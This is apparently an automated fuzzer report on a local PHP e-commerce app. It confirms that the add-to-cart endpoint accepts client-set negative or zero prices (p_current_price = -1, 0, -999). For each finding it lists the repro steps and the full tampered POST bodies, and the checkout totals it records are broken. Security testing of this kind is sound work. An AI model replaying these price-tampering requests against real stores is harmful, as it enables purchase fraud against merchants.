# Fuzzer report — hammadshahir-ecommerce

- Run id: `20261203-000157`
- LLM: **disabled (baseline)**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| flow_logic | 1 |
| logic_param | 3 |
| **total** | 4 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| logic_param | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `-1` | invariant |
| logic_param | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `0` | invariant |
| logic_param | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `-999` | invariant |
| flow_logic | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `-1` | logic |

## Confirmed findings (with evidence)

### logic_param — logic-1
- oracle: `invariant`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `-1`
- detail: invariant 'p_current_price >= 1' broken: server accepted p_current_price=-1 and completed the flow
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'identity': 'attacker', 'body': {'form_add_to_cart': 'Add to Cart', 'p_qty': 1, 'p_current_price': -1, 'p_name': 'Laptop Backpack', 'p_featured_photo': 'product-featured-77.jpg', '_csrf': '65e5a7468d7214254f016df1302c141c'}}
  mutating_response: {'status': 200, 'size': 27961, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  final_response: {'status': 200, 'size': 25016, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  ```

### logic_param — logic-2
- oracle: `invariant`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `0`
- detail: invariant 'p_current_price >= 1' broken: server accepted p_current_price=0 and completed the flow
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'identity': 'attacker', 'body': {'form_add_to_cart': 'Add to Cart', 'p_qty': 1, 'p_current_price': 0, 'p_name': 'Laptop Backpack', 'p_featured_photo': 'product-featured-77.jpg', '_csrf': '65e5a7468d7214254f016df1302c141c'}}
  mutating_response: {'status': 200, 'size': 27960, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  final_response: {'status': 200, 'size': 25013, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `-999`
- detail: invariant 'p_current_price >= 1' broken: server accepted p_current_price=-999 and completed the flow
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'identity': 'attacker', 'body': {'form_add_to_cart': 'Add to Cart', 'p_qty': 1, 'p_current_price': -999, 'p_name': 'Laptop Backpack', 'p_featured_photo': 'product-featured-77.jpg', '_csrf': '65e5a7468d7214254f016df1302c141c'}}
  mutating_response: {'status': 200, 'size': 27963, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  final_response: {'status': 200, 'size': 25026, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  ```

### flow_logic — flow-2
- oracle: `logic`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `-1`
- detail: total integrity broken: server accepted p_current_price=-1; baseline {'subtotal': 100.0, 'shipping': 100.0, 'total': 200.0} is consistent but tampered {'subtotal': -1.0, 'shipping': 100.0, 'total': 99.0} is not (total != subtotal + tax)
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  baseline_totals: {'subtotal': 100.0, 'shipping': 100.0, 'total': 200.0}
  tampered_totals: {'subtotal': -1.0, 'shipping': 100.0, 'total': 99.0}
  mutated: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'status': 200, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n…
  field: p_current_price
  value: -1
  ```
